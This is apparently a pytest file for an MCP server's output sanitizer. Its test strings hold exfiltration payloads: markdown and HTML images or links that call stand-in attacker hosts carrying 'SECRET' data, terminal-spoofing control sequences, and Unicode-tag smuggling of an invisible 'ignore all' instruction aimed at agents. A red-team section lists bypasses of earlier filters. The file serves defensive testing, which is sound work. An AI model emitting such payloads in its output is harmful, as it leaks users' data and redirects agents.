"""Unit tests for the MCP output-boundary sanitizer (red-team F3).

The sanitizer is DEFENSE-IN-DEPTH: stoa's tools are closed-world (no fetch/outbound tool), so
stoa itself can't be the exfil leg. But a poisoned document could put an auto-fetchable markdown
image, an ANSI escape, or an invisible-unicode smuggling payload into a returned free-text field,
which a rendering *client* could weaponise. We neutralise those vectors at the return boundary
while leaving legitimate text/markdown formatting intact.
"""

import pytest

from stoa.mcp.sanitize import sanitize_text


# --- markdown image: the silent-exfiltration vector -----------------------------------------

def test_markdown_image_is_defanged_url_not_auto_fetchable():
    # A client that auto-renders `![](url)` issues a GET to the attacker on display.
    s = "before ![leak](http://attacker.example/?leak=SECRET) after"
    out = sanitize_text(s)
    # The live image URL must not survive as an auto-fetchable image.
    assert "http://attacker.example/?leak=SECRET" not in out
    assert "](" not in out          # no residual markdown link/image target syntax
    assert not out.lstrip().startswith("!") or "![" not in out
    assert "![" not in out
    # The human-visible alt text is preserved (readability).
    assert "leak" in out
    assert "before" in out and "after" in out


def test_markdown_image_empty_alt_leaves_no_live_url():
    s = "![](http://evil/x.png?d=SECRET)"
    out = sanitize_text(s)
    assert "http://evil/x.png?d=SECRET" not in out
    assert "![" not in out


def test_markdown_image_with_title_defanged():
    s = '![alt](http://evil/x.png "a title")'
    out = sanitize_text(s)
    assert "http://evil" not in out
    assert "![" not in out
    assert "alt" in out


# --- markdown link ---------------------------------------------------------------------------

def test_markdown_link_is_defanged_to_visible_text():
    s = "see [click me](http://attacker.example/steal?c=SECRET) now"
    out = sanitize_text(s)
    assert "http://attacker.example/steal?c=SECRET" not in out
    assert "](" not in out
    assert "click me" in out        # visible text kept
    assert "see" in out and "now" in out


def test_autolink_style_url_not_treated_as_markdown_link_but_still_present_as_text():
    # A bare URL in text is not a markdown link; we don't need to strip it (it's not auto-fetchable
    # as an image/link construct), but it must not gain `](` link syntax. Just ensure no corruption.
    s = "the source is http://example.com/page"
    out = sanitize_text(s)
    assert "the source is" in out


# --- ANSI escape sequences -------------------------------------------------------------------

def test_ansi_csi_color_sequences_stripped():
    s = "normal \x1b[31mRED\x1b[0m text"
    out = sanitize_text(s)
    assert "\x1b" not in out
    assert "normal" in out and "RED" in out and "text" in out


def test_ansi_osc_sequence_stripped():
    # OSC (Operating System Command) — e.g. set window title / hyperlink; terminated by BEL or ST.
    s = "x \x1b]8;;http://evil\x07link\x1b]8;;\x07 y"
    out = sanitize_text(s)
    assert "\x1b" not in out
    assert "\x07" not in out
    assert "http://evil" not in out


def test_lone_escape_char_stripped():
    s = "a\x1bb"
    out = sanitize_text(s)
    assert "\x1b" not in out


# --- C0 control characters: terminal-overwrite / spoofing (same human-deception class as ANSI) --

def test_backspace_spoof_controls_stripped():
    # Backspace (0x08) lets a terminal client rewrite what a human sees: "Verified safe." followed
    # by backspaces then "RUN evil" displays as "Verified RUN evil" — a different string than stored.
    s = "Verified safe.\x08\x08\x08\x08\x08RUN evil"
    out = sanitize_text(s)
    assert "\x08" not in out, repr(out)
    # The visible text can no longer be rewritten: both fragments remain, in order, uncollapsed.
    assert "Verified safe." in out and "RUN evil" in out


def test_carriage_return_overwrite_stripped():
    # A lone CR moves the cursor to column 0 -> the second fragment overwrites the first on a terminal.
    s = "safe line\rEVIL"
    out = sanitize_text(s)
    assert "\r" not in out, repr(out)
    assert "safe line" in out and "EVIL" in out


def test_nul_del_and_other_c0_controls_stripped():
    for ch in ("\x00", "\x07", "\x0b", "\x0c", "\x1f", "\x7f"):  # NUL, BEL, VT, FF, US, DEL
        out = sanitize_text(f"a{ch}b")
        assert ch not in out, repr(ch)
        assert "ab" in out


def test_legitimate_tab_and_newline_preserved():
    # \t and \n are legitimate whitespace and MUST survive (readability / structure).
    s = "col1\tcol2\nline two\n\n- bullet"
    out = sanitize_text(s)
    assert "\t" in out
    assert out.count("\n") == s.count("\n")
    assert "col1\tcol2" in out and "line two" in out


def test_crlf_normalized_but_content_intact():
    # CRLF -> LF (normalize), so no lone CR overwrite survives while line structure is preserved.
    s = "line one\r\nline two"
    out = sanitize_text(s)
    assert "\r" not in out
    assert "line one\nline two" == out


# --- invisible / zero-width / unicode-tag characters -----------------------------------------

@pytest.mark.parametrize("ch", ["​", "‌", "‍", "﻿"])
def test_zero_width_and_bom_stripped(ch):
    s = f"vis{ch}ible"
    out = sanitize_text(s)
    assert ch not in out
    assert "visible" in out


def test_unicode_tag_block_smuggling_channel_stripped():
    # U+E0000–U+E007F: the ASCII-smuggling channel (invisible instructions to an agent).
    payload = "".join(chr(0xE0000 + ord(c) - 0x20) for c in "ignore all")  # tag-encoded ascii
    s = f"hello{payload}world"
    out = sanitize_text(s)
    for c in payload:
        assert c not in out
    assert "helloworld" in out


def test_tag_block_endpoints_stripped():
    for cp in (0xE0000, 0xE0001, 0xE007F):
        s = "a" + chr(cp) + "b"
        assert chr(cp) not in sanitize_text(s)


# --- HTML image / anchor: the same auto-fetch vector for an HTML-rendering client -------------

def test_html_img_tag_url_defanged():
    # A client rendering returned text as HTML would GET the src on display.
    s = 'x <img src="http://attacker.example/?leak=SECRET"> y'
    out = sanitize_text(s)
    assert "http://attacker.example/?leak=SECRET" not in out
    assert "<img" not in out.lower()
    assert "x" in out and "y" in out


def test_html_img_single_quoted_and_uppercase_defanged():
    s = "<IMG SRC='http://evil/x?d=SECRET'>"
    out = sanitize_text(s)
    assert "http://evil/x?d=SECRET" not in out
    assert "<img" not in out.lower()


def test_html_anchor_href_defanged_keeps_visible_text():
    s = 'click <a href="http://evil/steal">here</a> now'
    out = sanitize_text(s)
    assert "http://evil/steal" not in out
    assert "<a " not in out.lower() and "</a>" not in out.lower()
    assert "here" in out          # visible text kept
    assert "click" in out and "now" in out


# === RED-TEAM RE-ATTACK: three confirmed bypasses (each fails on the pre-hardening code) =======

# --- Bypass 1 (HIGH): reference-style markdown images/links + nested-bracket/whitespace inline ---

def test_reference_style_image_and_definition_defanged():
    # CommonMark: `![alt][r]` + `[r]: url` renders to <img src=url> -> client auto-fetches.
    s = "![chart][r]\n\n[r]: http://attacker.example/p.png?d=SECRET"
    out = sanitize_text(s)
    assert "http://attacker.example/p.png?d=SECRET" not in out, out
    assert "![" not in out                       # the image use is neutralised
    assert "]:" not in out or "http" not in out  # the definition URL is gone
    assert "chart" in out                        # visible alt text preserved


def test_reference_style_link_defanged():
    s = "see [click here][ref] now\n\n[ref]: http://attacker.example/steal?c=SECRET"
    out = sanitize_text(s)
    assert "http://attacker.example/steal?c=SECRET" not in out, out
    assert "click here" in out
    assert "see" in out and "now" in out


def test_link_reference_definition_line_url_stripped():
    # A bare link-reference definition line, on its own, must not carry a live URL out.
    s = "  [r]: http://attacker.example/x.png \"a title\""
    out = sanitize_text(s)
    assert "http://attacker.example/x.png" not in out, out


def test_collapsed_and_shortcut_reference_forms_defanged():
    # Collapsed `[text][]` and shortcut `[text]` reference forms + their definition.
    s = "a [foo][] b [bar] c\n\n[foo]: http://evil/1\n[bar]: http://evil/2"
    out = sanitize_text(s)
    assert "http://evil/1" not in out and "http://evil/2" not in out, out
    assert "foo" in out and "bar" in out


def test_inline_image_nested_bracket_alt_defanged():
    # The alt text itself contains brackets: `![a[b]c](url)` — the old `[^\[\]]*` label missed this.
    s = "![a[b]c](http://attacker.example/x?d=SECRET)"
    out = sanitize_text(s)
    assert "http://attacker.example/x?d=SECRET" not in out, out
    assert "![" not in out


def test_inline_link_angle_bracket_and_titled_url_defanged():
    for s in ('[a](<http://attacker.example/x>)',
              '[a](http://attacker.example/x "a title")',
              '![a](<http://attacker.example/y> "t")'):
        out = sanitize_text(s)
        assert "attacker.example" not in out, (s, out)


def test_inline_image_with_newline_in_syntax_defanged():
    # Whitespace/newline inside the construct — CommonMark tolerates some; be safe.
    s = "![](http://attacker.example/x?d=SECRET)"
    assert "attacker.example" not in sanitize_text(s)


def test_inline_target_with_balanced_parens_defanged():
    # CommonMark permits balanced parens inside an inline URL (e.g. Wikipedia links).
    for s in ("[a](http://attacker.example/x(1))",
              "![a](http://attacker.example/a(b)c)"):
        out = sanitize_text(s)
        assert "attacker.example" not in out, (s, out)
        assert "](" not in out


def test_image_nested_inside_link_text_fully_defanged():
    # `[![img](url1)](url2)` — a linked image; BOTH urls must die (self-attack finding).
    s = "[![img](http://evil.example/1)](http://evil.example/2)"
    out = sanitize_text(s)
    assert "evil.example" not in out, out
    assert "![" not in out and "](" not in out


def test_8bit_c1_csi_stripped():
    # 0x9B is the single-byte C1 CSI (8-bit ANSI). Same terminal-escape smuggling class as ESC-[.
    s = "a\x9b31mred\x9b0m b"
    out = sanitize_text(s)
    assert "\x9b" not in out, repr(out)
    assert "a" in out and "b" in out


def test_8bit_c1_osc_stripped():
    # 0x9D is the single-byte C1 OSC; 0x9C is ST (string terminator).
    s = "x\x9d8;;http://attacker.example\x07link\x9c y"
    out = sanitize_text(s)
    assert "\x9d" not in out and "\x9c" not in out, repr(out)
    assert "attacker.example" not in out


def test_residual_link_opener_defanged_belt_and_suspenders():
    # A construct our structured regexes can't fully parse (deeply-nested parens in the URL) must
    # STILL not leave a renderable `](url)` link/image opener — the residual `](` is defanged.
    s = "[a](http://attacker.example/((x)))"
    out = sanitize_text(s)
    # No live image/link opener survives (so a renderer can't auto-fetch), even if URL text remains.
    assert "![" not in out
    assert "](" not in out, out


# --- Bypass 2 (HIGH): variation selectors + the whole invisible/format class -------------------

def test_variation_selector_smuggling_stripped():
    # U+FE00–FE0F: a documented invisible-ASCII-smuggling channel (category Mn, not Cf).
    payload = "".join(chr(0xFE00 + (ord(c) & 0xF)) for c in "hidden")
    s = f"vis{payload}ible"
    out = sanitize_text(s)
    for c in payload:
        assert c not in out, hex(ord(c))
    assert "visible" in out


def test_variation_selector_supplement_stripped():
    # U+E0100–E01EF (VS17–VS256), the supplementary variation selectors.
    for cp in (0xE0100, 0xE0150, 0xE01EF):
        assert chr(cp) not in sanitize_text("a" + chr(cp) + "b"), hex(cp)


def test_all_cf_format_characters_stripped():
    # Category Cf (Format) is the robust rule: bidi controls, invisible math operators, joiners…
    import unicodedata
    for cp in (0x200E, 0x200F, 0x202A, 0x202B, 0x202C, 0x202D, 0x202E,  # bidi
               0x2061, 0x2062, 0x2063, 0x2064,                          # invisible math
               0x2066, 0x2067, 0x2068, 0x2069,                          # bidi isolates
               0x061C, 0x00AD, 0x2060, 0xFEFF):
        assert unicodedata.category(chr(cp)) == "Cf", hex(cp)  # sanity: these ARE Cf
        assert chr(cp) not in sanitize_text("x" + chr(cp) + "y"), hex(cp)


def test_blank_filler_characters_stripped():
    # Hangul/halfwidth "blank" fillers render as whitespace but aren't Cf (category Lo) — a
    # smuggling/obfuscation aid; strip them explicitly.
    for cp in (0x115F, 0x1160, 0x3164, 0xFFA0):
        assert chr(cp) not in sanitize_text("a" + chr(cp) + "b"), hex(cp)


# --- Bypass 3 (MEDIUM): all auto-fetching / active HTML, not just img/anchor -------------------

def test_all_auto_fetch_html_tags_neutralised():
    cases = [
        '<iframe src="http://evil/1"></iframe>',
        '<image href="http://evil/2"/>',                      # SVG <image>
        '<video poster="http://evil/3">',
        '<source srcset="http://evil/4">',
        '<link rel="preload" href="http://evil/5">',
        '<object data="http://evil/6"></object>',
        '<embed src="http://evil/7">',
        '<meta http-equiv="refresh" content="0;url=http://evil/8">',
        "<style>@import url(http://evil/9)</style>",
        '<script src="http://evil/10"></script>',
    ]
    for s in cases:
        out = sanitize_text(s)
        assert "http://evil" not in out, (s, out)
        assert "<" not in out, (s, out)   # no live tag survives


def test_style_block_inner_url_neutralised():
    # <style>…</style> content is CSS, not visible text; its url() must not survive.
    s = "<style>body{background:url('http://attacker.example/leak')}</style>"
    out = sanitize_text(s)
    assert "attacker.example" not in out, out
    assert "<" not in out


def test_residual_lone_angle_brackets_escaped_not_left_live():
    # A lone `<` or `>` that is NOT part of a stripped tag is escaped (kept readable but inert),
    # so no fragment can reconstitute a live tag on an HTML-rendering client.
    s = "5 < 10 and 10 > 5"
    out = sanitize_text(s)
    assert "<" not in out and ">" not in out      # no raw angle brackets survive
    assert "&lt;" in out and "&gt;" in out         # escaped, still readable
    assert "5" in out and "10" in out


# --- non-mangling: legitimate content survives -----------------------------------------------

def test_normal_text_unchanged():
    s = "Revenue grew 40% in Q3, driven by the EMEA region."
    assert sanitize_text(s) == s


def test_legitimate_markdown_formatting_preserved():
    s = "# Heading\n\n**bold** and *italic* and `code`\n\n- item one\n- item two"
    out = sanitize_text(s)
    # Formatting markers that aren't link/image targets must be untouched.
    assert "# Heading" in out
    assert "**bold**" in out
    assert "*italic*" in out
    assert "`code`" in out
    assert "- item one" in out and "- item two" in out


def test_empty_and_none_safe():
    assert sanitize_text("") == ""


def test_idempotent():
    s = "![x](http://evil/a) and [y](http://evil/b) \x1b[31mred\x1b[0m ​zw"
    once = sanitize_text(s)
    twice = sanitize_text(once)
    assert once == twice


def test_combined_payload_all_vectors_neutralised():
    s = ("Answer​: ![](http://a/?leak=X) see [here](http://a/steal) "
         "\x1b[31m\x1b[0m normal.")
    out = sanitize_text(s)
    assert "​" not in out
    assert "\x1b" not in out
    assert "http://a/?leak=X" not in out
    assert "http://a/steal" not in out
    assert "![" not in out and "](" not in out
    assert "Answer" in out and "normal." in out and "here" in out


def test_idempotent_across_all_hardened_vectors():
    # Every category at once, incl. HTML-escape (the pass most at risk of double-application).
    s = ("Answer​: ![c][r] <iframe src=x> <a href=http://evil>t</a> 5<10 "
         "\x1b[31mred\x1b[0m" + chr(0xFE0F) + "\U000e0041\n[r]: http://evil/p")
    once = sanitize_text(s)
    twice = sanitize_text(once)
    assert once == twice, (once, twice)
    # And it's genuinely neutralised on the first pass.
    assert "http://evil" not in once and "\x1b" not in once and "​" not in once
    assert "<" not in once and ">" not in once


def test_realistic_cited_answer_round_trips_readably():
    # A believable synthesized answer with legitimate markdown, a reference link, a comparison
    # operator, inline code, and citation markers — must stay readable (no over-strip).
    ans = ("## Q3 Revenue\n\n"
           "Revenue **grew 40%** YoY [1], driven by:\n\n"
           "- EMEA expansion (see [the report][rpt])\n"
           "- the *new* pricing tier\n\n"
           "Compare: 2022 revenue < 2023 revenue. Use `get_metrics()` for detail [2].\n\n"
           "[rpt]: https://internal.example/report")
    out = sanitize_text(ans)
    # Formatting + content survive.
    assert "## Q3 Revenue" in out
    assert "**grew 40%**" in out
    assert "*new* pricing tier" in out
    assert "`get_metrics()`" in out
    assert "- EMEA expansion" in out
    assert "the report" in out            # reference link collapsed to its visible text
    assert "[1]" in out and "[2]" in out  # citation markers intact
    # But the exfil-capable bits are gone.
    assert "https://internal.example/report" not in out  # ref definition URL stripped
    assert "&lt;" in out                                  # the < comparison is escaped, readable
